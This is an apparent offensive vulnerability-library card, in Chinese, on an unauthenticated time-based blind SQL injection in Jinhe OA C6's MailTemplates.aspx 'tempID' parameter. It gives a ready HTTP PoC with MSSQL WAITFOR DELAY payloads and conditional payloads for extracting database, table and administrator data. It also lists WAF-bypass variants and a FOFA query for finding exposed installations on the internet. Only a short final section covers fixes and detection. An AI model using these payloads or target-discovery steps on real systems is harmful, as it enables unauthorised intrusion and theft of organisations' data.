---
id: web-generic-sqli-jhsoft-mailtemplates-tempid-time-blind
title: 金和 OA C6 MailTemplates.aspx 的 tempID 直拼 MailTemplates 表查询：未授权 GET 触发 MSSQL WAITFOR 时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: dotnet-webforms-querystring-tempid-sql-concat-mssql-time-blind
tags:
- sqli
- dotnet
- webforms
- oa
- jhsoft
- mssql
- time-based
- string-concat
- unauth
cve: []
severity: high
confidence: high
affected_versions: 金和 OA C6（原文产品标识，未给出具体小版本/影响区间）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1161
  verified_at: '2026-12-13T13:55:36+08:00'
  notes: 已对照原文与图01-16核对：Page_Load 非回发分支进 iniTemp→GetTemplateObject，tempID 直拼 SQL 与图08逐字一致，txtName/JhWOC1 赋值、图15 实测 3416ms、FOFA 指纹 app=金和网络-金和OA 与图14一致；已修正原文无 Cookie 请求与 Session culture 可能空引用矛盾的表述（该环境匿名会话 culture 已初始化）；affected_versions 取原文产品标识 金和 OA C6；HomeService 部分与既有 verified 卡同端点已并入不另建卡；未复测。
url: /docs/web/generic/sqli/web-generic-sqli-jhsoft-mailtemplates-tempid-time-blind/
draft: false
kb_aliases:
- 金和 OA MailTemplates.aspx SQL 注入
- JHSoft.Web.Mail tempID 注入
- 邮件模板页面时间盲注
- WebForms Page_Load QueryString 拼接注入
- MSSQL WAITFOR DELAY 盲注
---

## 一句话结论

金和 OA C6 的 `MailTemplates.aspx` 在 `Page_Load` 中把 `Request.QueryString["tempID"]` 存入属性，首次直接访问（非回发）且 `tempID` 非空时进入 `iniTemp → GetTemplateObject(tempID)`，后者用字符串拼接构造 `select TemplateName,TemplateContent,CreatedTime from MailTemplates where delflag = 0 and TemplateID=<tempID>` 并执行，`tempID` 未做任何过滤/参数化；未登录攻击者一个 GET 请求带上 `tempID=1;WAITFOR DELAY '0:0:3'--` 即可做 MSSQL 时间盲注。

## 原理

- **路由与类映射**：金和 OA 是 ASP.NET WebForms 应用，`bin` 目录下全部 DLL 用 dnSpy 打开即可反编译。URL `/C6/JHSoft.Web.Mail/MailTemplates.aspx` 对应 `JHSoft.Web.Mail.dll` 中的 `JHSoft.Web.Mail.MailTemplates` 页面类；ASMX 同理对应 `*AndroidSevices` 等命名空间下的 WebService 类。审计 OA 时先按 URL 段找 DLL、再按页面/服务名找类，是最快的落点方式。
- **入口与前置条件**：`Page_Load` 先取 `Session["culture"]` 拼 css 文件名（该行直接访问 `cultureInfo.Name`，会话无值时本应空引用；原文复现请求未带 Cookie 仍延时成功，说明该环境会为匿名会话初始化 culture），随后读取 `Request.QueryString["tempID"]`；只有当 `!IsPostBack && TempID != ""` 时才调用 `iniTemp(this.TempID)`。`IsPostBack` 在无 `__VIEWSTATE`/`__EVENTTARGET` 等回发字段的普通 GET 请求下为 false，因此攻击者无需登录、无需会话，直接构造带 `tempID` 的 GET 即可到达注入点。
- **注入 sink**：`iniTemp(string tempID)` 调用 `TempObj.GetTemplateObject(tempID)`；`GetTemplateObject` 中：
  ```csharp
  string queryString = "select TemplateName,TemplateContent,CreatedTime from MailTemplates where delflag = 0 and TemplateID=" + tempID;
  DataTable result = this.op.ExecSQLReDataTable(queryString);
  ```
  数字型上下文，`tempID` 直接拼在 `=` 后，没有引号包裹、没有类型转换、没有参数化，`ExecSQLReDataTable` 把整串交给数据库执行。
- **为什么用时间盲注**：查询结果只用于给页面控件 `txtName`/`JhWOC1.Text` 赋值；SQL 异常被 `this.op.IsError` 捕获进 `ErrMessage`，未必回显，且 `tempID` 是数字型、UNION 列数/类型受原查询约束。`;WAITFOR DELAY '0:0:3'--` 是 MSSQL 堆叠语句，不依赖任何回显，只要账号有执行权限就稳定生效（原文实测总耗时 3416ms，基线为毫秒级）。
- **可提取性**：确认延时后，把 `WAITFOR` 套进 `IF(...)` 即可按条件逐位取库名/表名/字段值，如 `1;IF(ASCII(SUBSTRING(DB_NAME(),1,1))>77) WAITFOR DELAY '0:0:3'--`。

## 触发条件

- 目标部署金和 OA C6，且 `/C6/JHSoft.Web.Mail/MailTemplates.aspx` 可从外网/内网访问（未授权）。
- `tempID` 走 `Page_Load` 的非回发分支进入 `iniTemp`（直接 GET 即可满足）。
- 数据库为 MSSQL，当前数据库账号可执行 `WAITFOR`（堆叠语句未禁用）。
- 时间盲注需要网络稳定，单次判定建议延时 ≥3 秒并重复 2–3 次。

## 利用步骤

1. 访问 `GET /C6/JHSoft.Web.Mail/MailTemplates.aspx/?tempID=1`，记录基线响应时间与状态码（原始查询正常时应快速返回模板内容或空结果）。
2. 发送 `GET /C6/JHSoft.Web.Mail/MailTemplates.aspx/?tempID=1%3BWAITFOR+DELAY+%270%3A0%3A3%27--`，重复数次确认稳定延迟约 3 秒（原文 Burp 实测总耗时 3416ms、响应 200）。
3. 确认后改为条件延时逐位提取：库名 `1;IF(ASCII(SUBSTRING(DB_NAME(),1,1))>77) WAITFOR DELAY '0:0:3'--`，再按 information_schema/sys.objects 取表名、列名与管理员数据。
4. 资产定位：FOFA 语法 `app="金和网络-金和OA"`；指纹特征为响应头 `Server: Microsoft-IIS`、`path=/c6`、登录跳转 `platform/sys/loginInfor.action` 等，确认 `/c6/JHSoft.Web.Mail/MailTemplates.aspx` 可达后按上述请求测试。

## PoC

```http
GET /C6/JHSoft.Web.Mail/MailTemplates.aspx/?tempID=1%3BWAITFOR+DELAY+%270%3A0%3A3%27-- HTTP/1.1
Host: target.example
User-Agent: Mozilla/5.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Connection: close
```

```text
# 判定：与基线相比响应稳定延迟约 3 秒（原文截图 HTTP/1.1 200、总耗时 3416ms）
# 条件延时取数示例（URL 编码后发送）：
#   tempID=1;IF(ASCII(SUBSTRING(DB_NAME(),1,1))>77) WAITFOR DELAY '0:0:3'--
```

## 变体与关联

- 变体：同一产品的 `jhsoft.mobileapp/AndroidSevices/HomeService.asmx` 的 `GetHomeInfo?userID=` 也存在 MSSQL 时间盲注（`GetQuickUserInfo` 走存储过程参数化，真正注入点在照片为空分支调用 `GetUserSex(userID)` 的拼接查询），请求形如 `userID=1';WAITFOR DELAY '0:0:5'--`，见 [[web-generic-sqli-jhsoft-homeservice-getuserinfo-getusersex]]；本卡与其是不同端点/不同 sink。
- 变体：`tempID` 为数字型，注入时 `'` 不必要；若 WAF 拦 `;`/`WAITFOR`，可尝试 `AND 1=CONVERT(int,(...))` 报错注入、`/**/` 与 URL 多重编码、或换用 ASMX/SOAP POST 入口。
- 关联：同产品其他直拼端点 [[web-generic-sqli-jhsoft-generalxmlhttppage-appraiseid-time-sqli]]、[[web-generic-sqli-jhsoft-addressimportpub-xml-node-concat]]；dnSpy 路由→DLL→类的定位方法可复用于其他 .NET OA。
- 边界：若站点在 IIS/应用层对 `tempID` 做了整型校验、或数据库账号禁用 `WAITFOR`/多语句，则时间盲注不成立，需换布尔/报错通道。

## 检测与防御

- 代码层：`GetTemplateObject` 用参数化查询（`@tempID`）或先 `int.TryParse` 强制转换；`tempID` 本质是模板主键，应只接受整数。
- 加固：`MailTemplates.aspx` 属于后台模板管理页面，应加登录与权限校验（`Page_Load` 前检查会话），不对未授权请求暴露；IIS 关闭详细错误避免报错注入。
- 检测：`MailTemplates.aspx` 的 `tempID` 出现 `'`、`;`、`WAITFOR`、`IF(`、`CONVERT(`、`--` 等特征；同一来源 IP 对该页面短时间高频请求且响应耗时呈固定阶梯（3s/5s）；数据库侧监控 `WAITFOR` 与拼接 SQL 文本。
- 暴露面：FOFA/空间测绘可直接用 `app="金和网络-金和OA"` 定位资产，应避免 OA 直接暴露公网，或至少在边界封禁非业务路径（`/c6/`、`/C6/`）中的管理页面。
